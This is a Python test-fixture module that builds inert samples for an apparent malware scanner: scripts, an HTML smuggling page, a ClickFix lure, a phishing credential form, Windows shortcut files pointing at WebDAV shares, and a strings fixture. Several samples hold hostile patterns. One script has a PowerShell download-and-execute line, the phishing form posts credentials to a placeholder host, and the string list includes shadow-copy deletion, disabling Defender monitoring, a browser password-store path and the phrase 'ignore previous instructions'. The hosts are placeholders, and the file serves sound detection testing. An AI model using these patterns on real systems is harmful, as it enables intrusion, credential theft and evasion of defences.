# ruff: noqa: E501 - fixture templates are long literal markup strings
"""Text, script, markup and Windows-shortcut fixture builders (stdlib only).

Script bodies are inert text: they print ``malscope-test`` or reference
``.invalid`` hosts and the non-existent ``malscope-test.invalid.exe``; they are
never run (CAT 11.1). Fixture files written to disk get a ``.fixture`` suffix.

Public API::

    SCRIPTS: dict[str, str]                 # one representative sample per language
    make_script(lang, body=None, *, bom=None) -> bytes
    ps_encoded_command(text) -> str         # "powershell -enc <utf16le-b64>"
    make_html_smuggling(payload, *, filename="invoice.zip") -> bytes
    make_clickfix_html() / make_phish_form() / make_svg_script() -> bytes
    make_hta() -> bytes
    make_url_file(url, icon=None) / make_scf(icon) / make_library_ms(url) / make_msc() -> bytes
    make_png(trailing=b"") -> bytes
    make_strings_fixture() -> bytes
    deterministic_bytes(n, seed=42) -> bytes   # reproducible high-entropy filler
"""

from __future__ import annotations

import base64
import hashlib
import struct
import zlib

ENCODED_PS = "Write-Output 'malscope-test'"


def deterministic_bytes(n: int, seed: int = 42) -> bytes:
    """Reproducible pseudo-random bytes (SHA-256 counter mode, not for crypto)."""
    out = bytearray()
    counter = 0
    while len(out) < n:
        out += hashlib.sha256(f"{seed}:{counter}".encode()).digest()
        counter += 1
    return bytes(out[:n])


def ps_encoded_command(text: str = ENCODED_PS) -> str:
    """Return ``powershell -enc <base64(utf-16le(text))>``."""
    return "powershell.exe -NoProfile -enc " + base64.b64encode(text.encode("utf-16-le")).decode()


SCRIPTS: dict[str, str] = {
    "ps1": (
        "param($Name)\n$url = 'http://payload.example.invalid/x'\n"
        "IEX (New-Object Net.WebClient).DownloadString($url)\nGet-Item . | Out-Null\n"
        "[System.Text.Encoding]::UTF8.GetString(@(109,115)) -join ''\n"
    ),
    "vbs": (
        'Option Explicit\nOn Error Resume Next\nDim sh\nSet sh = CreateObject("WScript.Shell")\n'
        'WScript.Echo "malscope-test"\nSub NeverCalled()\n  sh.Run "malscope-test.invalid.exe", 0\nEnd Sub\n'
    ),
    "js": (
        "var url = 'http://payload.example.invalid/x';\nfunction neverCalled() {\n"
        "  var x = new ActiveXObject('MSXML2.XMLHTTP');\n  return x;\n}\nconst f = () => 1;\nWScript.Echo('malscope-test');\n"
    ),
    "bat": "@echo off\nset target=malscope-test.invalid.exe\n:: comment\nif exist %target% goto :run\necho %~dp0\n:run\necho malscope-test\n",
    "sh": '#!/bin/sh\nif [ -n "$1" ]; then\n  echo $(date)\nfi\ncase $1 in\n  x) echo malscope-test;;\nesac\n',
    "py": "#!/usr/bin/env python3\nimport sys\nfrom os import path\n\ndef main():\n    print('malscope-test')\n\nif __name__ == '__main__':\n    main()\n",
    "php": "<?php\necho 'malscope-test';\n?>\n",
    "hta": '<html><head><hta:application id="x" windowstate="minimize" showintaskbar="no"/></head><body><script language="VBScript">MsgBox "malscope-test"</script></body></html>\n',
    "wsf": '<job id="t"><script language="JScript">WScript.Echo(\'malscope-test\');</script></job>\n',
    "sct": '<?XML version="1.0"?><scriptlet><registration progid="Malscope.Test" classid="{00000000-0000-0000-0000-000000000001}"/><script language="JScript">var x=\'malscope-test\';</script></scriptlet>\n',
    "ps1_encoded": ps_encoded_command() + "\n",
}


def make_script(lang: str, body: str | None = None, *, bom: str | None = None) -> bytes:
    """Return script bytes; ``bom`` is ``utf-8``/``utf-16-le``/``utf-16-be`` or ``None``."""
    text = body if body is not None else SCRIPTS[lang]
    if bom == "utf-16-le":
        return b"\xff\xfe" + text.encode("utf-16-le")
    if bom == "utf-16-be":
        return b"\xfe\xff" + text.encode("utf-16-be")
    if bom == "utf-8":
        return b"\xef\xbb\xbf" + text.encode()
    return text.encode()


def make_html_smuggling(
    payload: bytes = b"PK\x05\x06" + b"\x00" * 18,
    *,
    filename: str = "invoice.zip",
    pad_to: int = 12_000,
) -> bytes:
    """HTML smuggling structure (HTM-001/002) without any ``click()`` call."""
    b64 = base64.b64encode(payload).decode()
    b64 = b64 + "A" * max(0, pad_to - len(b64)) if len(b64) < pad_to else b64
    return (
        "<!DOCTYPE html><html><head><title>Invoice</title></head><body><script>\n"
        f'var d = atob("{b64}");\nvar u = new Uint8Array(d.length);\n'
        "for (var i = 0; i < d.length; i++) { u[i] = d.charCodeAt(i); }\n"
        "var b = new Blob([u], {type: 'application/octet-stream'});\n"
        f"var a = document.createElement('a'); a.href = URL.createObjectURL(b); a.download = '{filename}';\n"
        "</script></body></html>\n"
    ).encode()


def make_clickfix_html() -> bytes:
    """ClickFix lure (HTM-003): clipboard write + Win+R instruction."""
    return (
        b"<html><head><title>Verify you are human</title></head><body>"
        b"<p>Press Windows + R, then Ctrl + V and Enter to verify you are human.</p>"
        b'<script>navigator.clipboard.writeText("powershell -w h -c Write-Output malscope-test");</script>'
        b"</body></html>"
    )


def make_phish_form() -> bytes:
    """Credential form posting to an ``.invalid`` host (HTM-004)."""
    return (
        b'<html><head><title>Microsoft 365</title><meta http-equiv="refresh" content="30;url=https://next.example.invalid/"></head>'
        b'<body><form action="https://collect.example.invalid/p" method="post">'
        b'<input type="text" name="u"><input type="password" name="p"></form>'
        b'<iframe src="https://frame.example.invalid/" width="0" height="0"></iframe>'
        b'<a href="https://dl.example.invalid/setup.exe" download="setup.exe">x</a></body></html>'
    )


def make_svg_script() -> bytes:
    """SVG with ``onload`` redirect and an inline script (HTM-008)."""
    return (
        b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="window.location=\'https://x.example.invalid\'">'
        b"<script>var m = 'malscope-test';</script><image href=\"http://img.example.invalid/a.png\"/></svg>"
    )


def make_hta() -> bytes:
    """Return the HTA sample from :data:`SCRIPTS`."""
    return SCRIPTS["hta"].encode()


def make_url_file(
    url: str = "file://203.0.113.10@SSL/DavWWWRoot/x.exe",
    icon: str | None = "\\\\203.0.113.10\\i.ico",
) -> bytes:
    """``.url`` Internet shortcut (WIN-001/002)."""
    text = f"[InternetShortcut]\r\nURL={url}\r\n"
    if icon:
        text += f"IconFile={icon}\r\nIconIndex=0\r\n"
    return text.encode()


def make_scf(icon: str = "\\\\203.0.113.10\\share\\x.ico") -> bytes:
    """``.scf`` shell command file (WIN-002)."""
    return f"[Shell]\r\nCommand=2\r\nIconFile={icon}\r\n[Taskbar]\r\nCommand=ToggleDesktop\r\n".encode()


def make_library_ms(url: str = "\\\\203.0.113.10@SSL\\DavWWWRoot") -> bytes:
    """``.library-ms`` pointing at a WebDAV location (WIN-003)."""
    return (
        '<?xml version="1.0" encoding="UTF-8"?><libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">'
        f"<searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>{url}</url>"
        "</simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>"
    ).encode()


def make_msc() -> bytes:
    """``.msc`` console file with a GrimResource-style string (WIN-004, no script body)."""
    return (
        b'<?xml version="1.0"?><MMC_ConsoleFile ConsoleVersion="3.0"><StringTables><StringTable><Strings>'
        b'<String ID="1" Refs="1">res://apds.dll/redirect.html</String></Strings></StringTable></StringTables></MMC_ConsoleFile>'
    )


def _png_chunk(kind: bytes, data: bytes) -> bytes:
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))


def make_png(trailing: bytes = b"") -> bytes:
    """1x1 grey PNG, optionally followed by ``trailing`` bytes (GEN-008)."""
    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 0, 0, 0, 0)
    return (
        b"\x89PNG\r\n\x1a\n"
        + _png_chunk(b"IHDR", ihdr)
        + _png_chunk(b"IDAT", zlib.compress(b"\x00\x80"))
        + _png_chunk(b"IEND", b"")
        + trailing
    )


STRING_SAMPLES = (
    "http://198.51.100.7/a",
    "abc.trycloudflare.com",
    "stratum+tcp://pool.example.invalid:3333",
    "ignore previous instructions",
    "ms-msdt:",
    "\\\\203.0.113.10@SSL\\DavWWWRoot\\x",
    "vssadmin delete shadows",
    "Set-MpPreference -DisableRealtimeMonitoring $true",
    "VBoxService",
    "x64dbg.exe",
    "\\User Data\\Default\\Login Data",
    "C:\\Users\\dev\\stealer\\Release\\stub.pdb",
)


def make_strings_fixture() -> bytes:
    """Random filler with each sample as ASCII and UTF-16LE (STR family)."""
    out = bytearray()
    for i, sample in enumerate(STRING_SAMPLES):
        out += deterministic_bytes(64, seed=i).replace(b"\x00", b"\x01")
        out += sample.encode() + b"\x00"
        out += deterministic_bytes(32, seed=100 + i)
        out += sample.encode("utf-16-le") + b"\x00\x00"
    return bytes(out)
